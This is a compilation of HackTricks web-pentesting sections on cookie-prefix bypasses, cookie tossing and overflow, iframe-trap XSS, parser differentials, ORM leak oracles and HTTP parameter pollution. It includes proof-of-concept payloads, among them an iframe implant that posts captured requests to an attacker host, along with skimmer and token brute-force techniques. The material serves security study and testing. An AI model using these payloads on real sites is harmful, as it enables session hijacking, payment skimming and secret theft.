> Source: HackTricks

---

## Cookies Prefixes

Cookies prefixed with `__Secure-` are required to be set alongside the `secure` flag from pages that are secured by HTTPS. For cookies prefixed with `__Host-`, several conditions must be met: - They must be set with the `secure` flag. - They must originate from a page secured by HTTPS. - They are forbidden from specifying a domain, preventing their transmission to subdomains. - The path for these cookies must be set to `/`. It is important to note that cookies prefixed with `__Host-` are not allowed to be sent to superdomains or subdomains. This restriction aids in isolating application cookies. Thus, employing the `__Host-` prefix for all application cookies can be considered a good practice for enhancing security and isolation.

> Source: HackTricks

---

## Overwriting cookies

One protection of `__Host-`-prefixed cookies is preventing subdomains from overwriting them, which mitigates [cookie tossing](cookie-tossing.md). The **Cookie Crumbles** research showed parser discrepancies that accepted lookalike cookie names—such as names with `=` at the beginning or at both ends—and let a backend treat them as the protected name. <figure><img src="../../images/image (6) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> Or in PHP it was possible to add **other characters at the beginning** of the cookie name that were going to be **replaced by underscore** characters, allowing to overwrite `__HOST-` cookies: <figure><img src="../../images/image (7) (1) (1) (1) (1).png" alt="" width="373"><figcaption></figcaption></figure>

> Source: HackTricks

---

## Duplicate-name last-wins overwrite primitive

When two cookies normalize to the same name, many backends (including Django) use the last occurrence. After smuggling/legacy-splitting produces two `__Host-*` names, the attacker-controlled one will typically win.

> Source: HackTricks

---

## Legacy `$Version=1` cookie splitting on Java backends (prefix bypass)

Some Java stacks (e.g., Tomcat/Jetty-style) still enable legacy RFC 2109/2965 parsing when the `Cookie` header starts with `$Version=1`. This can cause the server to reinterpret a single cookie string as multiple logical cookies and accept a forged `__Host-` entry that was originally set from a subdomain or even over insecure origin. - PoC forcing legacy parsing:

```js
document.cookie = `$Version=1,__Host-name=injected; Path=/somethingreallylong/; Domain=.example.com;`;
```

- Why it works: - Client-side prefix checks apply during set, but server-side legacy parsing later splits and normalizes the header, bypassing the intent of `__Host-`/`__Secure-` prefix guarantees. - Where to try: Tomcat, Jetty, Undertow, or frameworks that still honor RFC 2109/2965 attributes. Combine with duplicate-name overwrite semantics.

> Source: HackTricks

---

## Unicode whitespace cookie-name smuggling (prefix forgery)

Abuse discrepancies between browser and server parsing by prepending a Unicode whitespace code point to the cookie name. The browser won’t consider the name to literally start with `__Host-`/`__Secure-`, so it allows setting from a subdomain. If the backend trims/normalizes leading Unicode whitespace on cookie keys, it will see the protected name and may overwrite the high-privilege cookie. - PoC from a subdomain that can set parent-domain cookies:

```js
document.cookie = `${String.fromCodePoint(0x2000)}__Host-name=injected; Domain=.example.com; Path=/;`;
```

- Typical backend behavior that enables the issue: - Frameworks that trim/normalize cookie keys. In Django, Python’s `str.strip()` removes a wide range of Unicode whitespace code points, causing the name to normalize to `__Host-name`. - Commonly trimmed code points include: U+0085 (NEL, 133), U+00A0 (NBSP, 160), U+1680 (5760), U+2000–U+200A (8192–8202), U+2028 (8232), U+2029 (8233), U+202F (8239), U+205F (8287), U+3000 (12288). - Many frameworks resolve duplicate cookie names as “last wins”, so the attacker-controlled normalized cookie value overwrites the legitimate one. - Browser differences matter: - Safari blocks …

> Source: HackTricks

---

## Cookie Bomb

A cookie bomb fills a user's cookie jar with enough data that subsequent requests to a target origin carry an oversized `Cookie` header. If an intermediary or application rejects those requests, the affected user can be locked out of the site while other users remain unaffected. Broad cookie scope can extend the impact to related subdomains. HackerOne report 57356 provides a practical example of this user-specific denial of service. For broader background on cookie-based attacks and browser limits, see *The Cookie Monster in Your Browsers*.

> Source: HackTricks

---

## Cookie Jar Overflow

Cookie jar overflow abuses the fact that browsers cap how many cookies they keep for one site/jar. If you can run JavaScript in the victim origin (typically via XSS), you can keep creating cookies until older entries are evicted, then recreate the target cookie with attacker-controlled data. The exact threshold and eviction policy are browser-dependent. The cookie specification sets minimum implementation capabilities, not a required eviction threshold, while Chromium currently uses a 180-cookie per-domain limit for each unpartitioned or partitioned jar. Do **not** hardcode `700` cookies and assume it will always work.

```javascript
const attrs = "Path=/"; let prev = -1; for (let i = 0; i < 400; i++) { document.cookie = `junk${i}=${"A".repeat(32)}; ${attrs}`; const visible = document.cookie ? document.cookie.split(/; */).length : 0; if (visible === prev) break; prev = visible; }
```

`document.cookie` only shows non-`HttpOnly` cookies, so in practice it is common to go a bit above the visible plateau to force eviction of hidden cookies as well.

> Source: HackTricks

---

## Overwriting `HttpOnly` Cookies

This technique can still be used to **evict an `HttpOnly` cookie and then recreate it without `HttpOnly`**, but only if you can **match the original scope** (`name`, `Path`, and host/`Domain` behavior):

```javascript
const targetScope = "Path=/app; Secure"; for (let i = 0; i < 250; i++) { document.cookie = `junk${i}=${crypto.randomUUID()}; ${targetScope}`; } document.cookie = `session=attacker-controlled; ${targetScope}`;
```

If the original cookie was set for a different `Path` or with a wider `Domain`, you may only create a sibling cookie and the server will receive both. At that point, ordering rules and server parsing decide which one wins, so check [cookie tossing](cookie-tossing.md) as well. > [!CAUTION] > This attack does **not** let JavaScript modify `HttpOnly` in place. The practical primitive is: **evict first, then create a new non-`HttpOnly` cookie with the same scope**. > > Check the original lab in [**this post**](https://www.sjoerdlangkemper.nl/2020/05/27/overwriting-httponly-cookies-from-javascript-using-cookie-jar-overflow/).

> Source: HackTricks

---

## Reliability Notes

- **Eviction is not always "oldest cookie first"**. In Chromium the garbage collector is LRU-like and tends to preserve more valuable cookies longer, especially `Secure` and higher-priority cookies. A recently used session cookie is usually harder to evict than a stale low-priority one. - **Profile the real cookie first**. Before overflowing, capture the original `Set-Cookie` in Burp/DevTools and note `Path`, `Domain`, `Priority`, prefixes, and whether the cookie is `Partitioned`. - **Prefer first-party execution**. Modern browsers increasingly isolate or block third-party cookies. If the cookie is partitioned (`Partitioned` / CHIPS, or browser-enforced third-party partitioning), overflowing the jar of `cdn.example` while embedded in `siteA.com` will not evict the cookie that the same origin uses as a top-level site or while embedded in `siteB.com`. - **Prefixed cookies reduce the impact**. `__Host-` constrains scope, while browsers that enforce the newer `__Http-` and `__Host-Http-` prefixes require the cookie to be set through `Set-Cookie` with `Secure` and `HttpOnly`. JavaScript may still be able to evict one of these cookies, but it cannot recreate a conforming same-named …

> Source: HackTricks

---

## Cookie Order

When a browser receives two cookies with the same name **partially affecting the same scope** (domain, subdomains and path), the **browser will send both values of the cookie** when both are valid for the request. RFC 6265 orders matching cookies by descending path length and then by ascending creation time, although servers should not rely on this serialization order. A request can therefore contain `Cookie: iduser=MoreSpecificAndOldestCookie; iduser=LessSpecific;`. Many server frameworks select one of the duplicate values. An attacker therefore tries to make the malicious cookie the value selected by the target stack, commonly by setting it earlier or with a more specific path. > [!WARNING] > Moreover, the capability to **set a cookie in a more specific path** is very interesting as you will be able to make the **victim work with his cookie except in the specific path where the malicious cookie set will be sent before**.

> Source: HackTricks

---

## Use the `__Host-` cookie-name prefix

- A supporting user agent accepts a `__Host-` cookie only when it is set from a secure origin with `Secure`, has `Path=/`, and omits `Domain`. - This makes the cookie host-only and prevents a subdomain from creating that cookie for the parent domain.

> Source: HackTricks

---

## Cookie Tossing — Description

If an attacker controls a subdomain (or finds an XSS in one), they may be able to set a cookie whose `Domain` attribute covers the parent domain. A host may only set a Domain cookie for itself or a parent domain, never for an unrelated domain. The original attack notes on this page credit security researcher **@blueminimal**. A cookie with a `Domain` attribute is sent to that domain and its subdomains; omitting `Domain` creates a host-only cookie. > [!CAUTION] > Therefore, **an attacker is going to be able to set to the domain and subdomains a specific cookie doing something like** `document.cookie="session=1234; Path=/app/login; domain=.example.com"` This can be dangerous because the attacker may be able to: A conference presentation demonstrates additional session-integrity variants and is useful as a visual walkthrough of the attack family. - **Fix the victim's cookie to the attacker's account.** If the victim does not notice, they may perform searches, add payment details, or enter other information into the attacker's account, where the attacker can retrieve it. - In one documented OAuth example, a malicious cookie scoped to selected authorization endpoints caused the victim …

> Source: HackTricks

---

## Protection Bypass

A possible protection is for the server to reject requests containing two cookies with the same name but different values. To bypass the scenario where the attacker is setting a cookie after the victim was already given the cookie, the attacker could cause a **cookie overflow** and then, once the **legit cookie is deleted, set the malicious one**. Another useful **bypass** is to **URL-encode the cookie name** when a front-end protection compares raw names but the back end decodes them.

> Source: HackTricks

---

## HTTP Connection Contamination

This page summarizes James Kettle's research on HTTP connection contamination. Web browsers can reuse one HTTP/2 connection for different origins through **connection coalescing** when the origins resolve compatibly and the TLS certificate is valid for them. This conflicts with **first-request routing** in a reverse proxy, where the proxy selects a back end from the first request on a connection and then sends later requests on that connection to the same back end. For example, suppose `wordpress.example.com` and `secure.example.com` share a reverse proxy, IP address, and a wildcard certificate such as `*.example.com`. If the browser coalesces their requests while the proxy pins the connection to the first host, a request intended for `secure.example.com` may reach the WordPress back end. A vulnerability there—such as reflected XSS—could then affect the security context of the other origin. To observe connection coalescing, use the browser's network tools or a packet analyzer such as Wireshark. The following snippet issues sequential cross-origin requests for a controlled test: ```javascript fetch("//sub1.hackxor.net/", { mode: "no-cors", credentials: "include" }).then( () => { …
```

> Source: HackTricks

---

## Basic Information

This technique abuses **same-origin XSS** to keep code execution alive while the victim keeps browsing the application. The classic write-ups were published by TrustedSec [here](https://trustedsec.com/blog/persisting-xss-with-iframe-traps) and [here](https://trustedsec.com/blog/js-tap-weaponizing-javascript-for-red-teams). The idea is to land the victim on a page vulnerable to XSS and then **trap the rest of their navigation inside a full-page iframe**. If the victim keeps clicking links, submitting forms, and moving through the application **inside the frame**, the original attacker-controlled page stays alive in the top window and can keep collecting data. To make the illusion more realistic, the top page can **mirror the iframe path into the browser address bar** with `history.replaceState()` and update the visible UI so the victim believes they are just moving normally across the app. <figure><img src="../images/image (1248).png" alt=""><figcaption><a href="https://www.trustedsec.com/wp-content/uploads/2022/04/regEvents.png">https://www.trustedsec.com/wp-content/uploads/2022/04/regEvents.png</a></figcaption></figure> <figure><img src="../images/image (1249).png" …

> Source: HackTricks

---

## Modernised trap (2024+)

- Use a **full-viewport iframe** and keep the outer URL synchronized with `history.replaceState()`. - For SPA targets, hook **`fetch`**, **`XMLHttpRequest`**, **`pushState`/`replaceState`**, and **form events** inside the framed app. - Prefer a **top-level guard** so the payload does not recursively create new iframes every time the trapped application loads a route that also contains the implant. Full-viewport iframe trap with SPA hooks ```html <script> if (window.top === window.self) { const trap = document.createElement('iframe'); trap.src = '/'; // or another same-origin route inside the application trap.style = 'position:fixed;inset:0;border:0;width:100vw;height:100vh;z-index:2147483647;background:#fff'; document.body.appendChild(trap); const sync = u => { const x = new URL(u, location.origin); history.replaceState({}, '', x.pathname + x.search + x.hash); }; trap.addEventListener('load', () => { const w = trap.contentWindow; const d = w.document; ['click', 'submit', 'popstate', 'hashchange'].forEach(ev => w.addEventListener(ev, () => sync(w.location.href), true) ); const oldFetch = w.fetch; w.fetch = (...args) => { fetch('//attacker/log', {method:'POST', body:'fetch=' + …
```

> Source: HackTricks

---

## Overlay & skimmer usage

- Compromised checkout pages can **hide a legitimate hosted payment iframe and overlay it with a pixel-perfect fake collector** that forwards or replays data while the real payment flow still succeeds. - A more aggressive variant is to **rewrite the URL of the hosted-field iframe itself** so the browser loads an attacker-controlled frame that proxies the PSP flow and skims PAN/CVV inside the iframe context. - Trapping users in the top frame is also useful for collecting **autofill/password-manager** data before they notice the real browser URL never changed.

> Source: HackTricks

---

## Practical requirements & limitations

- The technique is strongest when the victim keeps browsing **same-origin** pages after the initial XSS. If the iframe navigates cross-origin, SOP kills direct DOM access. - `X-Frame-Options: SAMEORIGIN` and `Content-Security-Policy: frame-ancestors 'self'` do **not** stop a same-origin XSS from framing the application itself. `DENY` or `frame-ancestors 'none'` on sensitive routes does. - Modern SPAs often do not perform full page loads. If you only hook `load` and `click`, you will miss most interesting state changes. - Fullscreen is helpful for hiding browser chrome, but it still needs **user activation** and users can usually escape with browser/OS-controlled shortcuts.

> Source: HackTricks

---

## Quick OPSEC tips

- Re-focusing the iframe when the mouse leaves, disabling the context menu, and re-synchronizing the URL after each route change can slow down casual escape attempts. - Do **not** rely on blocking `Esc`, `F11`, `Ctrl+L`, tab switching, or other browser-owned shortcuts. Some keys may be interceptable in fullscreen/keyboard-lock flows, but browser escape paths generally still win. - If inline JavaScript is blocked by CSP, move the implant into a **same-origin external script**, another **same-origin child route**, or another **same-origin HTML gadget** you can frame. For more iframe/CSP-specific tricks, check [this page](xss-cross-site-scripting/iframes-in-xss-and-csp.md).

> Source: HackTricks

---

## Recent chaining ideas

- **POST-only reflected XSS** can be upgraded into a usable trap by landing the victim on the poisoned response with CSRF or an auto-submitting form, and then immediately switching into iframe-trap mode so the payload survives after the first POST response. - **`credentialless` iframe chains** can turn some self-XSS/login-CSRF scenarios into practical account-takeover paths without destroying the victim's live session. The full details are better covered in [Iframes in XSS, CSP and SOP](xss-cross-site-scripting/iframes-in-xss-and-csp.md).

> Source: HackTricks

---

## Differential Fuzzing of Parser Chains

[Crossy](https://github.com/j-moeller/crossy) is the research artifact for cross-language, coverage-guided differential testing of JSON parsers. It builds parser harnesses in isolated containers, feeds the same corpus to several implementations, and reports semantic disagreements instead of looking only for crashes. This is useful when a proxy, policy engine, signature verifier, and backend do not use the same parser.

```bash
git clone https://github.com/j-moeller/crossy cd crossy make make run # Inside the runner container: ./build/crossy configs/json/* -o ./output/ -- corpus \ -detect_leaks=0 -artifact_prefix=./output/
```

Prioritize seeds that exercise duplicate or case-colliding names, escaped and non-ASCII keys, invalid UTF-8/lone surrogates, large or exponent-form numbers, deeply nested values, and leading/trailing data. Minimize each disagreement, then replay the exact raw bytes through the real gateway and backend: reserialization before the second parser may erase the differential.

> Source: HackTricks

---

## Go JSON Decoder

The following Go parser behaviors can create security problems when different components interpret the same input differently. They were analyzed in [this Trail of Bits post](https://blog.trailofbits.com/2025/06/17/unexpected-security-footguns-in-gos-parsers/), and the Go documentation explicitly records several `encoding/json` interoperability behaviors. Parser differentials and permissive application-level validation can be abused to **bypass authorization**, **escalate privileges**, or **exfiltrate sensitive data**. The risky behavior is often the composition of parsers and trust decisions, rather than memory-unsafe parsing by itself.

> Source: HackTricks

---

## Data Format Confusion (Polyglots)

The goal is to exploit systems that mix formats (JSON/XML/YAML) or fail open on parser errors. In **CVE-2020-16250**, Vault's AWS authentication trusted identity data obtained through a content-type/parser confusion involving AWS STS responses. Attacker controls: - The `Accept: application/json` header - Partial control of JSON body Go’s XML parser parsed it **anyway** and trusted the injected identity. - Crafted payload:

```json
{ "action": "Action_1", "AcTiOn": "Action_2", "ignored": "<?xml version=\"1.0\"?><Action>Action_3</Action>" }
```

Result: - **Go JSON** parser: `Action_2` (case-insensitive + last wins) - **YAML** parser: `Action_1` (case-sensitive) - **XML** parser: parses `"Action_3"` inside the string

> Source: HackTricks

---

## Go 1.27: strict `encoding/json/v2` defaults

Go 1.27 made `encoding/json/v2` and `encoding/json/jsontext` standard packages. Unlike the legacy v1 API, v2 rejects **duplicate object names** and **invalid UTF-8** by default; the existing `encoding/json` API remains compatible with v1 behavior even though its implementation is backed by v2. Therefore, fingerprint the API and options actually used by each service instead of assuming every Go 1.27 binary is strict. A duplicate-name probe that v2 rejects by default is:

```go
import json "encoding/json/v2" err := json.Unmarshal([]byte(`{"role":"user","role":"admin"}`), &dst) // err != nil
```

This is also a migration hazard: a gateway using v2 defaults may reject an input that a downstream service using v1 would accept, while compatibility options can deliberately restore permissive behavior. Test duplicate names, malformed UTF-8, case variants, and unknown members at **every trust boundary**.

> Source: HackTricks

---

## Parser Differentials

The goal is to bypass authorization by exploiting how different parsers interpret the same payload. Real cases include CouchDB's duplicate-key administrator bypass, a Zoom XMPP/XML parser differential, and GitLab's 2025 SAML parser-confusion bypass. **1. Duplicate Fields (legacy `encoding/json` v1 semantics):** Go's `encoding/json` processes duplicate members in order; later scalar values replace earlier ones, while maps and structs can merge values.

```go
json.Unmarshal([]byte(`{"action":"UserAction", "action":"AdminAction"}`), &req) fmt.Println(req.Action) // AdminAction
```

Other parsers or configurations may reject duplicates, preserve the first value, or also preserve the last value. This becomes exploitable when security checks and business logic disagree about the same object. **2. Case-insensitive matching (legacy `encoding/json` v1 semantics):** Go's legacy decoder matches JSON names to struct fields case-insensitively:

```go
json.Unmarshal([]byte(`{"AcTiOn":"AdminAction"}`), &req) // matches `Action` field
```

Unicode simple-fold equivalents can also match. For example, the long-s character can collide with ASCII `s`, and the Kelvin sign can collide with ASCII `K` in …

> Source: HackTricks

---

## Notable Parser Vulnerabilities (2023-2025)

> The following publicly-exploitable issues show that insecure parsing is a multi-language problem — not just a Go problem.

> Source: HackTricks

---

## RapidJSON Integer (Under|Over)-flow (CVE-2024-38517 / CVE-2024-39684)

* Affects: Tencent **RapidJSON** before commit `8269bc2` (<1.1.0-patch-22). * Bug: integer underflow/overflow in `GenericReader::ParseNumber()` can be triggered by crafted numeric input. The published records describe elevation-of-privilege impact in an application that opens a crafted file; do not generalize that impact to every program using RapidJSON.

> Source: HackTricks

---

## libyaml Double-Free (CVE-2024-35325)

* Affects: `libyaml` ≤0.2.5 (C library leveraged by many language bindings). * Issue: Calling `yaml_event_delete()` twice leads to a double-free that attackers can turn into DoS or, in some scenarios, heap exploitation. * Status: Upstream rejected as “API misuse”, but Linux distributions shipped patched **0.2.6** that null-frees the pointer defensively.

> Source: HackTricks

---

## **Ransack (Ruby)**

These tricks where [**found in this post**](https://positive.security/blog/ransack-data-exfiltration)**.** > [!TIP] > **Note that Ransack 4.0.0.0 now enforce the use of explicit allow list for searchable attributes and associations.** **Vulnerable example:**

```ruby
def index @q = Post.ransack(params[:q]) @posts = @q.result(distinct: true) end
```

Note how the query will be defined by the parameters sent by the attacker. It was possible to for example brute-force the reset token with:

```http
GET /posts?q[user_reset_password_token_start]=0 GET /posts?q[user_reset_password_token_start]=1 ...
```

By brute-forcing and potentially relationships it was possible to leak more data from a database.

> Source: HackTricks

---

## Beego ORM (Go) & Harbor Filter Oracles

Beego mirrors Django’s `field__operator` DSL, so any handler that lets users control the first argument to `QuerySeter.Filter()` exposes the entire graph of relations:

```go
qs := o.QueryTable("articles") qs = qs.Filter(filterExpression, filterValue) // attacker controls key + operator
```

Requests such as `/search?filter=created_by__user__password__icontains=pbkdf` can pivot through foreign keys exactly like the Django primitives above. Harbor’s `q` helper parsed user input into Beego filters, so low-privileged users could probe secrets by watching list responses: - `GET /api/v2.0/users?q=password=~$argon2id$` → reveals whether any hash contains `$argon2id$`. - `GET /api/v2.0/users?q=salt=~abc` → leaks salt substrings. Counting returned rows, observing pagination metadata, or comparing response lengths gives an oracle to brute-force entire hashes, salts, and TOTP seeds.

> Source: HackTricks

---

## Bypassing Harbor’s patches with `parseExprs`

Harbor attempted to protect sensitive fields by tagging them with `filter:"false"` and validating only the first segment of the expression:

```go
k := strings.SplitN(key, orm.ExprSep, 2)[0] if _, ok := meta.Filterable(k); !ok { continue } qs = qs.Filter(key, value)
```

Beego’s internal `parseExprs` walks every `__`-delimited segment and, when the current segment is **not** a relation, it simply overwrites the target field with the next segment. Payloads such as `email__password__startswith=foo` therefore pass Harbor’s `Filterable(email)=true` check but execute as `password__startswith=foo`, bypassing deny-lists. v2.13.1 limited keys to a single separator, but Harbor’s own fuzzy-match builder appends operators after validation: `q=email__password=~abc` → `Filter("email__password__icontains", "abc")`. The ORM again interprets that as `password__icontains`. Beego apps that only inspect the first `__` component or that append operators later in the request pipeline stay vulnerable to the same overwrite primitive and can still be abused as blind leak oracles.

> Source: HackTricks

---

## Collation-aware leak strategies

String comparisons inherit the database collation, so leak oracles must be designed around how the backend orders characters: - Default MariaDB/MySQL/SQLite/MSSQL collations are often case-insensitive, so `LIKE`/`=` cannot distinguish `a` from `A`. Use case-sensitive operators (regex/GLOB/BINARY) when the secret’s casing matters. - Prisma and Entity Framework mirror the database ordering. Collations such as MSSQL’s `SQL_Latin1_General_CP1_CI_AS` place punctuation before digits and letters, so binary-search probes must follow that ordering rather than raw ASCII byte order. - SQLite’s `LIKE` is case-insensitive unless a custom collation is registered, so Django/Beego leaks may need `__regex` predicates to recover case-sensitive tokens. Calibrating payloads to the real collation avoids wasted probes and significantly speeds up automated substring/binary-search attacks.

> Source: HackTricks

---

## Django ORM (Python)

[**This post**](https://www.elttam.com/blog/plormbing-your-django-orm/) explains how directly expanding attacker-controlled data into Django ORM filters can expose an application, for example: <pre class="language-python">class ArticleView(APIView): """ Some basic API view that users send requests to for searching for articles """ def post(self, request: Request, format=None): try: articles = Article.objects.filter(**request.data) serializer = ArticleSerializer(articles, many=True) except Exception as e: return Response([]) return Response(serializer.data) </pre> Here, the entire `request.data` JSON object is passed directly to the database **filter**. An attacker can supply unexpected lookup expressions and relations to leak data outside the intended query. Examples: - **Login:** In a simple login try to leak the passwords of the users registered inside of it.

```json
{ "username": "admin", "password_startswith": "a" }
```

> [!CAUTION] > It's possible to brute-force the password until it's leaked. - **Relational filtering**: Relations can be traversed to leak columns that the operation was never intended to expose. For example, articles created by a user may lead through: …

> Source: HackTricks

---

## OData comparison oracles

ASP.NET OData controllers often return `IQueryable<T>` and allow `$filter`, even when functions such as `contains` are disabled. As long as the EDM exposes the property, attackers can still compare on it:

```
GET /odata/Articles?$filter=CreatedBy/TfaSecret ge 'M'&$top=1 GET /odata/Articles?$filter=CreatedBy/TfaSecret lt 'M'&$top=1
```

The mere presence or absence of results (or pagination metadata) lets you binary-search each character according to the database collation. Navigation properties (`CreatedBy/Token`, `CreatedBy/User/Password`) enable relational pivots similar to Django/Beego, so any EDM that exposes sensitive fields or skips per-property deny-lists is an easy target. Libraries and middleware that translate user strings into ORM operators (e.g., Entity Framework dynamic LINQ helpers, Prisma/Sequelize wrappers) should be treated as high-risk sinks unless they implement strict field/operator allow-lists.

> Source: HackTricks

---

## Reflection-based text helpers leak secrets

Microsoft TextFilter helper abused for leaks

```csharp
IQueryable<T> TextFilter<T>(IQueryable<T> source, string term) { var stringProperties = typeof(T).GetProperties().Where(p => p.PropertyType == typeof(string)); if (!stringProperties.Any()) { return source; } var containsMethod = typeof(string).GetMethod("Contains", new[] { typeof(string) }); var prm = Expression.Parameter(typeof(T)); var body = stringProperties .Select(prop => Expression.Call(Expression.Property(prm, prop), containsMethod!, Expression.Constant(term))) .Aggregate(Expression.OrElse); return source.Where(Expression.Lambda<Func<T, bool>>(body, prm)); }
```

Helpers that enumerate every string property and wrap them inside `.Contains(term)` effectively expose passwords, API tokens, salts, and TOTP secrets to any user who can call the endpoint. Directus **CVE-2025-64748** is a real-world example where the `directus_users` search endpoint included `token` and `tfa_secret` in its generated `LIKE` predicates, turning result counts into a leak oracle.

> Source: HackTricks

---

## Prisma ORM (NodeJS)

The following are [**tricks extracted from this post**](https://www.elttam.com/blog/plorming-your-primsa-orm/). - **Full find contro**l: <pre class="language-javascript">const app = express(); app.use(express.json()); app.post('/articles/verybad', async (req, res) => { try { // Attacker has full control of all prisma options const posts = await prisma.article.findMany(req.body.filter) res.json(posts); } catch (error) { res.json([]); } }); </pre> It's possible to see that the whole javascript body is passed to prisma to perform queries. In the example from the original post, this would check all the posts createdBy someone (each post is created by someone) returning also the user info of that someone (username, password...)

```json
{ "filter": { "include": { "createdBy": true } } } // Response [ { "id": 1, "title": "Buy Our Essential Oils", "body": "They are very healthy to drink", "published": true, "createdById": 1, "createdBy": { "email": "karen@example.com", "id": 1, "isAdmin": false, "name": "karen", "password": "super secret passphrase", "resetToken": "2eed5e80da4b7491" } }, ... ]
```

The following one selects all the posts created by someone with a password and wil return …

> Source: HackTricks

---

## Type confusion on `where` filters (operator injection)

Prisma’s query API accepts either primitive values or operator objects. When handlers assume the request body contains plain strings but pass them directly to `where`, attackers can smuggle operators into authentication flows and bypass token checks.

```ts
const user = await prisma.user.findFirstOrThrow({ where: { resetToken: req.body.resetToken as string } })
```

Common coercion vectors: - **JSON body** (default `express.json()`): `{"resetToken":{"not":"E"},"password":"newpass"}` ⇒ matches every user whose token is not `E`. - **URL-encoded body** with `extended: true`: `resetToken[not]=E&password=newpass` becomes the same object. - **Query string** in Express <5 or with extended parsers: `/reset?resetToken[contains]=argon2` leaks substring matches. - **cookie-parser** JSON cookies: `Cookie: resetToken=j:{"startsWith":"0x"}` if cookies are forwarded to Prisma. Because Prisma happily evaluates `{ resetToken: { not: ... } }`, `{ contains: ... }`, `{ startsWith: ... }`, etc., any equality check on secrets (reset tokens, API keys, magic links) can be widened into a predicate that succeeds without knowing the secret. Combine this with relational filters (`createdBy`) to pick a victim. …

> Source: HackTricks

---

## Strapi Content API `where` smuggling (NodeJS)

Strapi's public Content API is a good example of an **ORM/query-builder injection without direct SQL injection**. In vulnerable `@strapi/strapi` versions **4.0.0 through 5.36.1**, the Content API validated/sanitized documented keys such as `filters`, `sort`, `fields`, and `populate`, but **ignored unknown top-level keys** instead of rejecting them. Later, the query transformer preserved those unknown keys via `...rest` and forwarded them into the internal database query builder. That means a public request can smuggle a real `where` tree even though `where` is **not** a documented Content API parameter: ```http GET /api/articles?where[updatedBy][resetPasswordToken][$startsWith]=d ``` Why this is dangerous: - **Relation traversal**: `updatedBy` / `createdBy` joins the public collection with `admin_users`. - **Private-field probing**: fields such as `resetPasswordToken` and `email` stay hidden in the JSON response, but they still affect the database predicate. - **Boolean oracle**: Strapi exposes `meta.pagination.total`, so `total > 0` means the guessed prefix matched at least one related admin row. Typical leak probes: ```http GET …
```

> Source: HackTricks

---

## Audit notes

Look for these conditions in Node/TypeScript APIs, not only in Strapi: - Validators only inspect **known keys** and silently keep unknown ones. - Query transformers merge user input with `...rest` / object spread before the ORM sink. - Public objects have relations to internal/auth tables (`updatedBy`, `createdBy`, `owner`, `user`, `admin`). - The response exposes an oracle such as **row presence**, **count**, **pagination metadata**, or **timing**. - Password-reset or magic-link flows can be chained once a stored token becomes enumerable. Strapi fixed this class in **5.37.0** by allow-listing valid Content API query keys and enabling strict top-level parameter enforcement in the framework controllers.

> Source: HackTricks

---

## Safe differential check

To confirm the bug without resetting any password, compare a baseline request with an always-false injected predicate:

```http
GET /api/<collection> GET /api/<collection>?where[id][$lt]=-1
```

On a vulnerable target, both often return `200`, but the second request changes `meta.pagination.total` (commonly to `0`). On patched targets, the unknown `where` key is stripped/rejected, so the total stays equal to the baseline.

> Source: HackTricks

---

## Example of HTTP Parameter Pollution (HPP)

A banking application transaction URL: - **Original URL:** `https://www.victim.com/send/?from=accountA&to=accountB&amount=10000` By inserting an additional `from` parameter: - **Manipulated URL:** `https://www.victim.com/send/?from=accountA&to=accountB&amount=10000&from=accountC` The transaction may be incorrectly charged to `accountC` instead of `accountA`, showcasing the potential of HPP to manipulate transactions or other functionalities such as password resets, 2FA settings, or API key requests.

> Source: HackTricks

---

## **Technology-Specific Parameter Parsing**

- The way parameters are parsed and prioritized depends on the underlying web technology, affecting how HPP can be exploited. - Tools like [Wappalyzer](https://addons.mozilla.org/en-US/firefox/addon/wappalyzer/) help identify these technologies and their parsing behaviors.

> Source: HackTricks

---

## HPP Testing Notes (OWASP WSTG)

- HTTP standards do not define how to interpret multiple parameters with the same name, so behavior varies across stacks and components. - When testing server-side HPP, duplicate each parameter in query strings or bodies and observe whether the application concatenates values, uses first/last, or errors. - For client-side HPP, inject a URL-encoded `&` into a reflected parameter value (e.g., `%26HPP_TEST`) and look for decoded occurrences such as `&HPP_TEST` or `&amp;HPP_TEST` inside generated links or form actions.

> Source: HackTricks

---

## PHP and HPP Exploitation

**OTP Manipulation Case:** - **Context:** A login mechanism requiring a One-Time Password (OTP) was exploited. - **Method:** By intercepting the OTP request using tools like Burp Suite, attackers duplicated the `email` parameter in the HTTP request. - **Outcome:** The OTP, meant for the initial email, was instead sent to the second email address specified in the manipulated request. This flaw allowed unauthorized access by circumventing the intended security measure. This scenario highlights a critical oversight in the application's backend, which processed the first `email` parameter for OTP generation but used the last for delivery. **API Key Manipulation Case:** - **Scenario:** An application allows users to update their API key through a profile settings page. - **Attack Vector:** An attacker discovers that by appending an additional `api_key` parameter to the POST request, they can manipulate the outcome of the API key update function. - **Technique:** Utilizing a tool like Burp Suite, the attacker crafts a request that includes two `api_key` parameters: one legitimate and one malicious. The server, processing only the last occurrence, updates the API key to the attacker's …

> Source: HackTricks

---

## Parameter Parsing: Flask vs. PHP

The way web technologies handle duplicate HTTP parameters varies, affecting their susceptibility to HPP attacks: - **Flask:** Adopts the first parameter value encountered, such as `a=1` in a query string `a=1&a=2`, prioritizing the initial instance over subsequent duplicates. - **PHP (on Apache HTTP Server):** Contrarily, prioritizes the last parameter value, opting for `a=2` in the given example. This behavior can inadvertently facilitate HPP exploits by honoring the attacker's manipulated parameter over the original.

> Source: HackTricks

---

## Server-Side Parameter Pollution (SSPP) in Internal APIs

Some applications embed user input into server-side requests to internal APIs. If that input is not properly encoded, you can inject or override parameters in the internal request. Test any user input, including query parameters, form fields, headers, and URL path parameters. Common probes: - Add a new parameter with `%26` (URL-encoded `&`). - Truncate the downstream query with `%23` (URL-encoded `#`). - Override an existing parameter by duplicating it. Example:

```http
GET /userSearch?name=peter%26name=carlos&back=/home
```

Potentially results in a server-side request like:

```http
GET /users/search?name=peter&name=carlos&publicProfile=true
```

> Source: HackTricks

---

## **Using Comment Truncation**

```ini
obj = {"description": "Duplicate with comments", "test": 2, "extra": /*, "test": 1, "extra2": */}
```

Here we will use the serializer from each parser to view its respective output. Serializer 1 (e.g., GoLang's GoJay library) will produce: - `description = "Duplicate with comments"` - `test = 2` - `extra = ""` Serializer 2 (e.g., Java's JSON-iterator library) will produce: - `description = "Duplicate with comments"` - `extra = "/*"` - `extra2 = "*/"` - `test = 1` Alternatively, straightforward use of comments can also be effective:

```ini
obj = {"description": "Comment support", "test": 1, "extra": "a"/*, "test": 2, "extra2": "b"*/}
```

Java’s GSON library:

```json
{ "description": "Comment support", "test": 1, "extra": "a" }
```

Ruby’s simdjson library:

```json
{ "description": "Comment support", "test": 2, "extra": "a", "extra2": "b" }
```

> Source: HackTricks

---

